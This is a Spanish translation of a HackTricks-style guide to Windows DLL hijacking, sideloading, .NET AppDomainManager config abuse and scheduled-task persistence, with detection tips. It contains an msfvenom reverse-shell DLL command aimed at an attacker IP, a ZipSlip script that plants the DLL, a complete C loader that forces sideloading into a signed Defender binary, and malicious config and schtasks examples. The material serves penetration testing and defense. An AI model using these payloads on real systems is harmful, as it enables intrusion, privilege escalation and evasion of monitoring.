# <span class="translation-source-anchor" id="dll-hijacking"></span>Secuestro de DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Información básica

El secuestro de DLL consiste en manipular una aplicación de confianza para que cargue una DLL maliciosa. Este término abarca varias tácticas, como **la suplantación, la inyección y la carga lateral de DLL**. Se utiliza principalmente para ejecutar código y lograr persistencia y, con menos frecuencia, para escalar privilegios. Aunque aquí se hace hincapié en la escalada, el método de secuestro es el mismo para todos los objetivos.

### <span class="translation-source-anchor" id="common-techniques"></span>Técnicas comunes

Se emplean varios métodos para secuestrar DLL; su eficacia depende de la estrategia que utilice la aplicación para cargarlas:<sup>[[4]](#references)</sup>

1. **Reemplazo de DLL**: sustituir una DLL auténtica por una maliciosa, opcionalmente mediante la interposición de DLL para conservar la funcionalidad de la DLL original.
2. **Secuestro del orden de búsqueda de DLL**: colocar la DLL maliciosa en una ruta de búsqueda anterior a la de la legítima, aprovechando el patrón de búsqueda de la aplicación.
3. **Secuestro de DLL fantasma**: crear una DLL maliciosa para que la cargue una aplicación que cree que se trata de una DLL requerida pero inexistente.
4. **Redirección de DLL**: modificar parámetros de búsqueda como `%PATH%` o los archivos `.exe.manifest` / `.exe.local` para dirigir la aplicación a la DLL maliciosa.
5. **Reemplazo de DLL en WinSxS**: sustituir la DLL legítima por una contraparte maliciosa en el directorio WinSxS, método que suele asociarse con la carga lateral de DLL.
6. **Secuestro de DLL mediante ruta relativa**: colocar la DLL maliciosa en un directorio controlado por el usuario junto con la aplicación copiada, de forma similar a las técnicas de ejecución mediante proxy binario.

Una aplicación también puede implementar su **propio cargador de DLL**. Un proceso con privilegios puede enumerar un directorio secundario, como `Libraries` o `Plugins`, y pasar una DLL seleccionada a un proceso auxiliar, independientemente del orden de búsqueda normal de DLL de Windows. Si otra cuenta puede crear archivos en ese directorio exacto, considéralo un indicio para investigar: confirma la identidad del proceso, la ACL efectiva del directorio, la regla de selección de archivos y la existencia de una operación de carga accesible. Que se pueda escribir en un directorio junto a un ejecutable no demuestra que el proceso cargue DLL desde allí.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Incorporación de importaciones a un PE después de la instalación

La carga lateral clásica deja intacto el PE de confianza y se impone en la resolución de nombres de DLL. En cambio, la **incorporación de importaciones** modifica un PE que el programa de confianza ya ha cargado. El atacante añade un descriptor de importación y las entradas de búsqueda/IAT asociadas para una DLL bajo su control. Cuando Windows resuelve recursivamente esa dependencia, asigna la DLL añadida y ejecuta su código de inicialización dentro del proceso, que por lo demás es legítimo. Se trata de una modificación del PE en disco, no de la misma operación que reemplazar un puntero de función de la IAT activo por un hook en tiempo de ejecución.<sup>[[31]](#references)[[32]](#references)</sup>

El PE modificado puede ser una DLL intermediaria del proveedor, en lugar del ejecutable iniciado por el usuario o el Programador de tareas. Una cadena reutilizable es:<sup>[[32]](#references)</sup>

1. Copia el ejecutable legítimo y sus dependencias en un directorio controlado por el atacante.
2. Modificar las estructuras de importación de una dependencia para que hagan referencia a la DLL maliciosa, conservando las exportaciones esperadas y el comportamiento normal de la dependencia.
3. Configurar una tarea programada o de ejecución automática para iniciar el ejecutable legítimo. El cargador asigna en memoria la dependencia modificada y, luego, la DLL recién importada. Consulta [Escalada de privilegios con Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) para enumerar tareas.
4. Evita realizar tareas costosas en `DllMain`; el cargador observado creó un subproceso de trabajo y continuó allí el descifrado por etapas.

Esto difiere de un ataque a la cadena de suministro del proveedor cuando el paquete del proveedor está limpio y la modificación de las importaciones se produce después de la instalación. Analiza todos los módulos del directorio preparado, no solo el EXE anfitrión: compara las listas de importaciones de las dependencias y sus hashes con una instalación de confianza, verifica las firmas e investiga los binarios del proveedor que se inicien desde ubicaciones escribibles inesperadas, como `C:\ProgramData`. Una tarea programada que apunte a un informador de fallos o actualizador copiado en un directorio de ese tipo es un indicio especialmente útil.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Secuestro de AppDomainManager (`<exe>.config` + ensamblado del atacante)

El sideloading clásico de DLL no es la única forma de hacer que un proceso de confianza de **.NET Framework** cargue código del atacante. Si el ejecutable de destino es una aplicación **administrada** , el CLR también consulta un **archivo de configuración de la aplicación** cuyo nombre corresponde al del ejecutable (por ejemplo, `Setup.exe.config`). Ese archivo puede definir un **AppDomainManager** personalizado. Si la configuración apunta a un ensamblado controlado por el atacante y ubicado junto al EXE, el CLR lo carga **antes de la ruta de ejecución normal de la aplicación** y lo ejecuta dentro del proceso de confianza.<sup>[[24]](#references)</sup>

Según el esquema de configuración de .NET Framework de Microsoft, deben estar presentes tanto `<appDomainManagerAssembly>` como `<appDomainManagerType>` para que se utilice el administrador personalizado.<sup>[[16]](#references)[[17]](#references)</sup>

Configuración mínima:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Administrador mínimo:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Notas prácticas:
- Esta técnica es específica de **.NET Framework** . Depende del análisis de la configuración del CLR, no del orden de búsqueda de DLL de Win32.
- El anfitrión debe ser realmente un **EXE administrado**. Para un análisis rápido: `sigcheck -m target.exe`, `corflags target.exe` o busca el **encabezado de tiempo de ejecución de CLR** en los metadatos PE.
- El nombre del archivo de configuración debe coincidir exactamente con el nombre del ejecutable (`<binary>.config`) y normalmente se encuentra **junto al EXE**.
- Esto resulta útil con **binarios firmados de Microsoft o de proveedores** , porque el EXE de confianza permanece intacto mientras el ensamblado administrado malicioso se ejecuta dentro del proceso.
- Si ya tienes un directorio de instalación o actualización escribible, el secuestro de AppDomainManager puede utilizarse como **primera etapa**, seguido del sideloading clásico de DLL o de la carga reflexiva en etapas posteriores.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Tipo firmado de AppDomainManager como mecanismo de configuración

El secuestro habitual de la configuración de AppDomainManager descrito arriba apunta a un ensamblado del atacante. Otra vía de .NET Framework utiliza un **ensamblado firmado**, preparado junto al anfitrión o disponible por otros medios, cuyo tipo de administrador lee datos auxiliares controlados por el atacante. El atacante sigue necesitando controlar el `.exe.config` adyacente al anfitrión administrado y los archivos secundarios; la firma del ensamblado elegido no hace que sus datos de configuración sean seguros. El mecanismo de configuración corresponde al comportamiento establecido de AppDomainManager, mientras que la cadena de tipos firmados descrita a continuación se observó en el análisis de NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

En esa cadena, la configuración selecciona `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` de `Microsoft.HostIntegration.Connectors`. Durante la inicialización, busca `fabric.config` en el directorio de la aplicación. Una entrada `customType` especifica `System.Resources.ResXResourceSet` y proporciona `Resources.resx` como argumento del constructor, llegando así a un analizador de recursos sin incluir una DLL de administrador creada por un atacante. Esto requiere que el ensamblado firmado relacionado con AppFabric y las clases de framework indicadas se resuelvan en el destino; no es una propiedad universal de cualquier EXE administrable.<sup>[[35]](#references)</sup> Un AppDomainManager configurado también requiere una aplicación de plena confianza; de lo contrario, el CLR lanza `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

El contenido de `Resources.resx` es el punto de deserialización, no un simple archivo de datos; consulta [De RESX a BinaryFormatter y XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). En la fase documentada, el cargador XAML también derivaba su clave AES del hash SHA-256 de la **línea de comandos completa del host en minúsculas** y usaba los primeros 16 bytes del blob decodificado como IV. Por tanto, reproducir los archivos con una línea de comandos distinta hace que el descifrado falle antes de que se cargue el siguiente XAML.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager como descargador + inicializador de tarea programada

Un patrón de intrusión práctico consiste en combinar el EXE administrable de confianza con un `*.config` malicioso y una DLL AppDomainManager maliciosa que actúa únicamente como **inicializador pequeño**:<sup>[[25]](#references)</sup>

1. El usuario inicia un instalador o actualizador firmado de .NET desde una ubicación creíble, como `%USERPROFILE%\Downloads`.
2. La configuración adyacente hace que el CLR cargue el ensamblado del atacante **antes** de que comience la lógica legítima de la aplicación.
3. El administrador malicioso aplica una **restricción de ruta** (por ejemplo, solo continúa si el EXE host se ejecuta desde `Downloads` y solo permite que la segunda fase se ejecute desde `%LOCALAPPDATA%`).
4. Si la comprobación se supera, descarga la carga útil real en una ruta donde el usuario pueda escribir, como `%LOCALAPPDATA%\PerfWatson2.exe`, e instala la persistencia mediante una tarea programada.

Por qué importa esta variante:
- El EXE host firmado permanece sin cambios, por lo que un análisis inicial que solo calcule el hash del binario principal puede pasar por alto la intrusión.
- Es común la **evasión del análisis basada en rutas** : mover el conjunto ZIP/EXE/DLL al Escritorio, a Temp o a una ruta de sandbox puede interrumpir deliberadamente la cadena.
- La DLL AppDomainManager de primera fase puede ser diminuta y discreta mientras la implantación real se descarga más tarde.

Ejemplo mínimo de persistencia que suele observarse con este patrón:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` significa **el nivel más alto disponible** para ese usuario o sesión; por sí solo no garantiza la escalada a SYSTEM.
- A menudo, esta técnica se clasifica mejor como **ejecución/persistencia mediante abuso de la configuración de .NET** que como secuestro clásico del orden de búsqueda de DLL ausentes, aunque los operadores suelen encadenar ambas técnicas.

Indicadores para la detección:
- Ejecutables de .NET firmados iniciados desde **rutas de extracción de ZIP**, `Downloads`, `%TEMP%` u otras carpetas donde el usuario puede escribir, con un **junto a ellos** `<exe>.config`.
- Nuevas tareas programadas cuya acción apunta a `%LOCALAPPDATA%`, `%APPDATA%` o `Downloads` y cuyos nombres imitan actualizadores de navegadores o proveedores.
- Procesos de arranque administrados de corta duración que descargan inmediatamente otro EXE y luego inician `schtasks.exe`.
- Muestras que se cierran pronto si la ruta del ejecutable no coincide con un directorio de perfil de usuario esperado.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Secuestro de una tarea programada existente para volver a iniciar la cadena de carga lateral

Para lograr persistencia, no busque únicamente **crear una tarea nueva**. Algunos grupos de intrusión esperan a que un instalador legítimo cree una **tarea normal de actualización** y luego **reescriben la acción de la tarea** para que el nombre, el autor y el desencadenador existentes sigan resultando familiares para los defensores.

Flujo de trabajo reutilizable:
1. Instale o ejecute el software legítimo e identifique la tarea que crea normalmente.
2. Exporte el XML de la tarea y anote los valores actuales de `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Reemplace solo la acción para que la tarea inicie su **EXE de host confiable** desde un directorio de preparación con permisos de escritura para el usuario, que luego carga lateralmente el payload real o lo carga mediante AppDomain.
4. Vuelva a registrar el mismo nombre de tarea en lugar de crear un artefacto de persistencia nuevo y evidente.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Por qué es más sigiloso:
- El nombre de la tarea puede seguir pareciendo legítimo (por ejemplo, el de un actualizador de un proveedor).
- El **servicio del Programador de tareas** la inicia, por lo que la validación del proceso padre o antecesor suele detectar la cadena de programación esperada en lugar de `explorer.exe`.
- Los equipos de DFIR que solo buscan **nombres de tareas nuevos** pueden pasar por alto una tarea cuyo registro ya existía, pero cuya acción ahora apunta a `%LOCALAPPDATA%`, `%APPDATA%` u otra ruta controlada por el atacante.

Pistas rápidas para la búsqueda:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Compare el XML de `C:\Windows\System32\Tasks\*` y los metadatos de `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` con una línea de base.
- Genere una alerta cuando una **tarea de actualización con apariencia de proveedor** se ejecute desde **directorios con permisos de escritura para el usuario** o inicie un EXE de .NET con un archivo `*.config` en el mismo directorio.

> [!TIP]
> Para ver una cadena paso a paso que combina preparación mediante HTML, configuraciones AES-CTR e implantes .NET con carga lateral de DLL, consulte el flujo de trabajo siguiente.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Vincular una etapa cargada lateralmente a la línea de comandos del servicio

Una DLL cargada lateralmente puede requerir más que el EXE de host esperado y el nombre de la DLL. Mandiant describió un cargador que vincula el descifrado del payload a un argumento de línea de comandos y al nombre de su ejecutable de host.<sup>[[33]](#references)</sup> En una cadena posterior respaldada por un servicio, un host legítimo copiado cargó un `mscoree.dll` contiguo, que exportaba `LockClrVersion` y solo descifraba su etapa integrada después de derivar una clave AES-128 a partir del argumento del servicio y del nombre base del ejecutable de host. Cada entrada se truncaba o rellenaba con bytes NUL hasta alcanzar 16 bytes; la clave byte a byte era `argument XOR embedded_key XOR executable_basename` y, a continuación, el payload se descifraba con AES-CBC sin relleno. Cambiar el nombre del host o iniciarlo sin el argumento esperado modifica la clave e impide que esta etapa se descifre, aunque la DLL siga cargándose. Conserva el argumento de línea de comandos y el nombre base exactos al reproducir o analizar esta variante.<sup>[[34]](#references)</sup>

Esto es una **barrera de carga útil superpuesta a la carga lateral habitual de DLL**, no una nueva regla de orden de búsqueda de DLL ni, por sí sola, un mecanismo de escalada de privilegios. El contexto de seguridad del servicio determina el nivel de privilegios resultante. El [flujo de trabajo de C2 mediante problemas/archivos de GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) documenta por separado el transporte posterior.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Búsqueda de DLL que faltan

La forma más habitual de encontrar DLL que faltan en un sistema es ejecutar [Procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) de Sysinternals y **establecer** los **dos filtros siguientes**:

![Técnicas comunes: búsqueda de DLL que faltan. La forma más habitual de encontrar DLL que faltan en un sistema es ejecutar Procmon de Sysinternals y establecer los dos filtros siguientes](<../../../images/image (961).png>)

![Técnicas comunes: búsqueda de DLL que faltan. La forma más habitual de encontrar DLL que faltan en un sistema es ejecutar Procmon de Sysinternals y establecer los dos filtros siguientes](<../../../images/image (230).png>)

y mostrar solo la **actividad del sistema de archivos**:

![Técnicas comunes: búsqueda de DLL que faltan. Y mostrar solo la actividad del sistema de archivos](<../../../images/image (153).png>)

Si buscas **DLL que falten en general** , **déjalo** ejecutándose durante unos **segundos**.\
Si buscas una **DLL que falte dentro de un ejecutable específico**, establece otro filtro, como **«Nombre del proceso» «contiene» `<exec name>`**, ejecútalo y detén la captura de eventos.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Explotación de DLL que faltan

Para escalar privilegios, busca una **DLL que un proceso con privilegios intente cargar** desde una ubicación en la que puedas escribir. Esto puede ocurrir si controlas un directorio que se busca antes que el directorio que contiene la DLL legítima, o si la DLL solicitada no existe y puedes escribir en uno de los directorios buscados.

### <span class="translation-source-anchor" id="dll-search-order"></span>Orden de búsqueda de DLL

**En la** [**documentación de Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **puedes encontrar información específica sobre cómo se cargan las DLL.**

Las **aplicaciones de Windows** buscan DLL siguiendo un conjunto de **rutas de búsqueda predefinidas**, en un orden determinado. El secuestro de DLL se produce cuando se coloca estratégicamente una DLL maliciosa en uno de estos directorios para que se cargue antes que la DLL auténtica. Una forma de evitarlo es asegurarse de que la aplicación use rutas absolutas al hacer referencia a las DLL que necesita.

A continuación se muestra el **orden de búsqueda de DLL en sistemas de 32 bits** :

1. El directorio desde el que se cargó la aplicación.
2. El directorio del sistema. Usa la función [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) para obtener la ruta de este directorio.(_C:\Windows\System32_)
3. El directorio del sistema de 16 bits. No hay ninguna función que obtenga la ruta de este directorio, pero se busca en él. (_C:\Windows\System_)
4. El directorio de Windows. Usa la función [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) para obtener la ruta de este directorio.
   1. (_C:\Windows_)
5. El directorio actual.
6. Los directorios indicados en la variable de entorno PATH. Ten en cuenta que esto no incluye la ruta por aplicación especificada por la clave del Registro **App Paths** . La clave **App Paths** no se usa al calcular la ruta de búsqueda de DLL.

Ese es el orden de búsqueda **predeterminado** con **SafeDllSearchMode** habilitado. Cuando está deshabilitado, el directorio actual pasa al segundo lugar. Para deshabilitar esta función, crea el valor del Registro **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** y establécelo en 0 (está habilitado de forma predeterminada).

Si se llama a la función [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) con **LOAD_WITH_ALTERED_SEARCH_PATH** , la búsqueda comienza en el directorio del módulo ejecutable que **LoadLibraryEx** está cargando.

Por último, una DLL se puede cargar mediante su ruta absoluta en lugar de por su nombre. En ese caso, Windows solo busca la propia DLL en esa ruta; las dependencias solicitadas por nombre siguen el orden de búsqueda aplicable.

Hay otras formas de modificar el orden de búsqueda, pero no las explicaré aquí.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Encadenar una escritura arbitraria de archivos con el secuestro de una DLL faltante

**Técnica relacionada:** [cambio de punto de montaje mediante bloqueo oportunista frente a una reparación con privilegios](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Usa los filtros de **ProcMon** (`Process Name` = EXE objetivo, `Path` termina en `.dll`, `Result` = `NAME NOT FOUND`) para recopilar los nombres de las DLL que el proceso busca pero no encuentra.<sup>[[14]](#references)</sup>
2. Si el binario se ejecuta según una **programación/como servicio**, al colocar una DLL con uno de esos nombres en el **directorio de la aplicación** (entrada n.º 1 del orden de búsqueda), se cargará la próxima vez que se ejecute. En un caso con un escáner .NET, el proceso buscó `hostfxr.dll` en `C:\samples\app\` antes de cargar la copia real desde `C:\Program Files\dotnet\fxr\...`.
3. Crea una DLL de carga útil (por ejemplo, un shell inverso) con cualquier exportación: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Si tu primitiva es una **escritura arbitraria de archivos al estilo ZipSlip**, crea un ZIP cuya entrada salga del directorio de extracción para que la DLL termine en la carpeta de la aplicación:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Entrega el archivo al buzón o recurso compartido supervisado; cuando la tarea programada vuelva a iniciar el proceso, este cargará la DLL maliciosa y ejecutará tu código como la cuenta del servicio.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Ubicación determinada por la configuración en un directorio de carga lateral de DLL

Una **configuración de recursos** obtenida de forma remota, no solo un manifiesto de actualización del ejecutable, puede determinar dónde guarda un cliente los archivos descargados. En las versiones afectadas de Sogou Input Method para Windows anteriores a la 16.10, `SGTool.exe --appid=scdreg -update` obtenía por HTTP la configuración de los iconos del diccionario de marca. La respuesta usaba AES-256-CBC con una clave y un IV incluidos en `SGTool.exe`, por lo que el cifrado no autenticaba el servidor. Un atacante que controlara la resolución DNS o la respuesta HTTP podía proporcionar una configuración cifrada modificada. Se podían cambiar conjuntamente las URL de descarga, los valores `md5` correspondientes y los campos de destino de `icon`; la suma de comprobación validaba los archivos elegidos por el atacante, no su procedencia del proveedor.<sup>[[36]](#references)</sup>

Sigue la **secuencia: campo de configuración → archivo guardado → activador de ejecución**. En este caso, las entradas de iconos falsificadas guardaron un ejecutable firmado como `\SogouInput\Components\SogouComMgr.exe` y una DLL como `\SogouInput\Components\libcef.dll`. Una instalación o carga posterior de un componente inició el administrador sustituido, que cargó la DLL adyacente. Como alternativa, el administrador legítimo podía iniciar el ejecutable auxiliar preparado desde un directorio `\Components\biz_center\<version_number>\` con versión al procesar `-invoke BizCenterComBundle BizCenterCom`; el auxiliar cargaba entonces la DLL contigua. Estas vías no pueden usarse simultáneamente: la primera sustituye al administrador que necesita la segunda. Ambas pueden interrumpir la aplicación, y una nueva versión del componente puede omitir el directorio preparado con versión. La ejecución se produce en el contexto del componente, no necesariamente con privilegios elevados. Para consultar el límite relacionado de metadatos/sumas de comprobación sin autenticación, vea [secuestro del actualizador automático](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Forzar la carga lateral mediante RTL_USER_PROCESS_PARAMETERS.DllPath

Una forma avanzada de influir de manera determinista en la ruta de búsqueda de DLL de un proceso recién creado consiste en establecer el campo DllPath en RTL_USER_PROCESS_PARAMETERS al crear el proceso con las API nativas de ntdll. Al proporcionar aquí un directorio controlado por el atacante, se puede obligar a un proceso de destino que resuelva una DLL importada por nombre (sin una ruta absoluta y sin usar las marcas de carga segura) a cargar una DLL maliciosa desde ese directorio.

Idea clave
- Construya los parámetros del proceso con RtlCreateProcessParametersEx y proporcione un DllPath personalizado que apunte a la carpeta que controla (por ejemplo, el directorio donde se encuentra su instalador/desempaquetador).
- Cree el proceso con RtlCreateUserProcess. Cuando el binario de destino resuelva una DLL por nombre, el cargador consultará el DllPath proporcionado durante la resolución, lo que permite una carga lateral fiable incluso si la DLL maliciosa no está en el mismo directorio que el EXE de destino.

Notes/limitations
- Esto afecta al proceso secundario que se está creando; es distinto de SetDllDirectory, que solo afecta al proceso actual.
- El destino debe importar una DLL por nombre o cargarla mediante LoadLibrary (sin una ruta absoluta y sin usar LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- No se puede secuestrar KnownDLLs ni las rutas absolutas codificadas. Las exportaciones reenviadas y SxS pueden alterar la precedencia.

Ejemplo mínimo en C (ntdll, cadenas anchas, gestión de errores simplificada):

<details>
<summary>Ejemplo completo en C: forzar la carga lateral de DLL mediante RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Ejemplo de uso operativo
- Coloque un xmllite.dll malicioso (que exporte las funciones requeridas o actúe como proxy de la DLL real) en el directorio DllPath.
- Inicie un binario firmado que se sepa que busca xmllite.dll por nombre usando la técnica anterior. El cargador resuelve la importación mediante el DllPath proporcionado y carga lateralmente su DLL.

Se ha observado que esta técnica se utiliza en la práctica para impulsar cadenas de carga lateral de varias etapas: un iniciador inicial deja una DLL auxiliar, que luego inicia un binario firmado por Microsoft y susceptible de secuestro con un DllPath personalizado para forzar la carga de la DLL del atacante desde un directorio de preparación.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Secuestro de AppDomainManager de .NET mediante `.exe.config`

En los destinos de **.NET Framework** , la carga lateral puede realizarse **antes de `Main()`** sin modificar la memoria, aprovechando el archivo **`.exe.config`** adyacente de la aplicación. En lugar de depender únicamente del orden de búsqueda de DLL de Win32, el atacante coloca un EXE legítimo de .NET junto a un archivo de configuración malicioso y uno o varios ensamblados controlados por el atacante.

Cómo funciona la cadena:<sup>[[15]](#references)[[22]](#references)</sup>
1. Se inicia el EXE anfitrión y el **CLR lee `<exe>.config`**.
2. La configuración establece **`<appDomainManagerAssembly>`** y **`<appDomainManagerType>`** para que el entorno de ejecución cree una instancia de un `AppDomainManager` controlado por el atacante.
3. El administrador malicioso obtiene **ejecución antes de `Main()`** dentro del proceso anfitrión de confianza.
4. La misma configuración puede hacer que el CLR resuelva primero los ensamblados locales (por ejemplo, `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) y debilitar la validación y la telemetría del entorno de ejecución sin aplicar parches en línea.

Patrón típico de campaña (el anidamiento exacto puede variar según la directiva y la versión del CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Por qué es útil:
- **`<probing privatePath="."/>`** mantiene la resolución de ensamblados en el directorio de la aplicación y convierte la carpeta en una superficie predecible para la carga lateral.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** trasladan la ejecución al código del atacante durante la inicialización del CLR, antes de que se ejecute la lógica legítima de la aplicación.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** puede permitir que una aplicación con plena confianza cargue ensamblados sin firmar o manipulados sin que se produzca un error de validación de nombre seguro.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** evita las redirecciones de la directiva del editor a ensamblados más recientes.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** hace más determinista la selección del entorno de ejecución.<sup>[[21]](#references)</sup>
